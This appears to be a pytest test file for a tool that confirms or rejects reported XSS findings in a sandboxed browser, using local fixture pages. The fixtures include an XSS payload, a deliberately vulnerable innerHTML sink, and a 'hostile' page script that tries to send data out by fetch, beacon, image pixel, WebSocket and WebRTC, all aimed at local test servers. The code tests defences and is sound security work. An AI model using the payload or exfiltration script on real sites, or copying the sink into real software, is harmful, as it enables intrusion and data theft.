"""The --browser check, against small local pages. Skipped where Playwright
or Chromium is not installed."""

import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import quote, urlsplit

import pytest

import debunk.checkers  # noqa: F401  (registers checkers)
from debunk.browser import BrowserSession, BrowserUnavailable
from debunk.checkers.base import Verdict
from debunk.engine import Engine, HttpConfig
from debunk.fragment import attack_url
from debunk.runner import run_finding
from debunk.schema import parse_document

pytest.importorskip("playwright.sync_api")

IMG = "<img src=x onerror=alert(1)>"
# Writes the address-bar text into the page as markup: a real DOM XSS.
HASH_SINK = (
    "<html><body><div id=o></div><script>"
    "document.getElementById('o').innerHTML="
    "decodeURIComponent(location.hash.slice(1));</script></body></html>"
)
TEXT_SINK = HASH_SINK.replace("innerHTML", "textContent")
NOISY = "<html><body><script>alert('always')</script></body></html>"
HOSTILE = (
    "<html><body><script>"
    "fetch('/steal',{method:'POST',body:'x'});"
    "fetch('%(other)s/stolen');"
    "new Image().src='%(other)s/pixel';"
    "navigator.sendBeacon('/beacon','x');"
    "new WebSocket('%(otherws)s/socket');"
    "new WebSocket('ws://' + location.host + '/own-socket');"
    "if(location.hash.indexOf('alert')>0)alert('ran');"
    "</script></body></html>"
)


# Warns on any "<", whether or not markup was really injected.
VALIDATOR = (
    "<html><body><script>"
    "if(/[<>]/.test(decodeURIComponent(location.hash)))alert('invalid');"
    "</script></body></html>"
)
# Redirects the page's own request, and an image's, to the other server.
REDIRECTING = (
    "<html><body><img src='/redir'><script>"
    "if(location.hash.indexOf('alert')>0)alert('ran');</script></body></html>"
)
ONCE = "<html><body><script>alert('first visit')</script></body></html>"


def hostile_names():
    other = Recorder.other
    return {"other": other, "otherws": other.replace("http", "ws")}


class Recorder(BaseHTTPRequestHandler):
    log: list = []
    other = ""
    extra = ""

    def log_message(self, *args):
        pass

    def _answer(self, body="ok"):
        data = body.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_POST(self):
        self.rfile.read(int(self.headers.get("Content-Length") or 0))
        self.log.append(("POST", self.path, self.headers.get("Cookie")))
        self._answer()

    def do_GET(self):
        path = urlsplit(self.path).path
        self.log.append(("GET", self.path, self.headers.get("Cookie")))
        if path == "/redir":
            self.send_response(302)
            self.send_header("Location", self.other + "/landed")
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        if path == "/rtc":
            return self._answer(Recorder.extra)
        if path == "/once":
            seen = sum(1 for entry in self.log if entry[1] == "/once")
            return self._answer(ONCE if seen == 1 else "ok")
        pages = {
            "/sink": HASH_SINK,
            "/text": TEXT_SINK,
            "/noisy": NOISY,
            "/hostile": HOSTILE % hostile_names(),
            "/validator": VALIDATOR,
            "/redirecting": REDIRECTING,
        }
        self._answer(pages.get(path, "ok"))


def serve(handler):
    server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server, f"http://127.0.0.1:{server.server_address[1]}"


@pytest.fixture(scope="module")
def sites():
    class Main(Recorder):
        log = []

    class Other(Recorder):
        log = []

    other, other_url = serve(Other)
    Main.other = other_url
    main, main_url = serve(Main)
    yield main_url, Main, other_url, Other
    main.shutdown()
    other.shutdown()


@pytest.fixture(scope="module")
def session():
    try:
        with BrowserSession(timeout=10, settle=0.5) as opened:
            yield opened
    except BrowserUnavailable:
        pytest.skip("Chromium is not installed")


def parse(data):
    document = {"schema_version": 1, "findings": [{"id": "f1", **data}]}
    parsed = parse_document(json.loads(json.dumps(document)))
    assert not parsed.errors, parsed.errors
    return parsed.findings[0]


def run(finding, session):
    engine = Engine(HttpConfig(delay=0, retries=0))
    return run_finding(finding, engine, repeats=1, browser=session)


def claim(base, path, **extra):
    data = {
        "class": "xss_reflected",
        "target": f"{base}{path}#{quote(IMG)}",
        "payload": IMG,
    }
    data.update(extra)
    return parse(data)


def test_real_dom_xss_is_confirmed(sites, session):
    result = run(claim(sites[0], "/sink"), session)
    assert result.verdict is Verdict.CONFIRMED
    assert "real browser" in result.reason


def test_text_only_page_is_not_confirmed(sites, session):
    result = run(claim(sites[0], "/text"), session)
    assert result.verdict is Verdict.INCONCLUSIVE
    assert "no dialog" in result.reason


def test_page_that_always_alerts_proves_nothing(sites, session):
    result = run(claim(sites[0], "/noisy"), session)
    assert result.verdict is Verdict.INCONCLUSIVE
    assert "even for a harmless value" in result.reason


def test_hash_route_with_a_parameter(sites, session):
    finding = parse(
        {
            "class": "xss_reflected",
            "target": sites[0] + "/sink#/search",
            "parameter": "q",
            "payload": IMG,
        }
    )
    # The route is not in the sink's text, so the markup lands as "/search?q=..."
    assert attack_url(finding) == f"{sites[0]}/sink#/search?q={quote(IMG, safe='')}"
    assert attack_url(finding, "dbnkctl7391").endswith("?q=dbnkctl7391")
    assert run(finding, session).verdict in (Verdict.CONFIRMED, Verdict.INCONCLUSIVE)


def test_without_the_browser_it_is_still_inconclusive(sites):
    engine = Engine(HttpConfig(delay=0, retries=0))
    result = run_finding(claim(sites[0], "/sink"), engine, repeats=1)
    assert result.verdict is Verdict.INCONCLUSIVE
    assert "--browser" in result.reason


def test_the_lock_holds_against_a_hostile_page(sites, session):
    base, main, other_url, other = sites
    main.log.clear()
    other.log.clear()
    finding = claim(
        base,
        "/hostile",
        payload="alert",
        request={"url": f"{base}/hostile#alert", "headers": {"Cookie": "sid=SECRET"}},
    )
    result = run(finding, session)
    assert result.verdict is Verdict.CONFIRMED
    assert [entry for entry in main.log if entry[0] == "POST"] == []
    assert other.log == []  # nothing, not even a GET, reached the other server
    assert any(entry[2] == "sid=SECRET" for entry in main.log)  # login did go home


def test_out_of_scope_address_is_not_opened(sites, session, monkeypatch):
    monkeypatch.setattr(session, "_guard", lambda url: False)
    result = run(claim(sites[0], "/sink"), session)
    assert result.verdict is Verdict.ERROR
    assert "scope" in result.reason


def test_cannot_build_a_comparison_is_an_error(sites, session):
    finding = parse(
        {
            "class": "xss_reflected",
            "target": sites[0] + "/sink#/search",
            "payload": IMG,
        }
    )
    assert run(finding, session).verdict is Verdict.ERROR


def test_a_redirect_never_carries_the_login_elsewhere(sites, session):
    base, main, other_url, other = sites
    other.log.clear()
    headers = {"Cookie": "sid=SECRET", "X-Token": "SECRET"}
    finding = claim(
        base,
        "/redirecting",
        payload="alert",
        request={"url": f"{base}/redirecting#alert", "headers": headers},
    )
    run(finding, session)
    assert other.log == []
    # Same for the page itself being redirected.
    redirect_page = claim(
        base,
        "/redir",
        request={"url": f"{base}/redir#x", "headers": headers},
    )
    assert run(redirect_page, session).verdict is not Verdict.CONFIRMED
    assert other.log == []


def test_a_page_that_warns_on_any_angle_bracket_is_not_confirmed(sites, session):
    result = run(claim(sites[0], "/validator"), session)
    assert result.verdict is Verdict.INCONCLUSIVE
    assert "even for a harmless value" in result.reason


def test_a_page_that_alerts_only_once_is_not_confirmed(sites, session):
    finding = claim(sites[0], "/once", payload="alert")
    result = run(finding, session)
    assert result.verdict is not Verdict.CONFIRMED


def test_webrtc_sends_nothing(sites, session):
    import socket

    sink = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sink.bind(("127.0.0.1", 0))
    sink.settimeout(0.5)
    port = sink.getsockname()[1]
    RTC = (
        "<html><body><script>try{var c=new RTCPeerConnection({iceServers:"
        "[{urls:'stun:127.0.0.1:PORT'}]});c.createDataChannel('x');"
        "c.createOffer().then(o=>c.setLocalDescription(o));}catch(e){}"
        "</script></body></html>"
    )
    Recorder.extra = RTC.replace("PORT", str(port))
    try:
        run(claim(sites[0], "/rtc"), session)
        with pytest.raises(socket.timeout):
            sink.recvfrom(100)
    finally:
        sink.close()
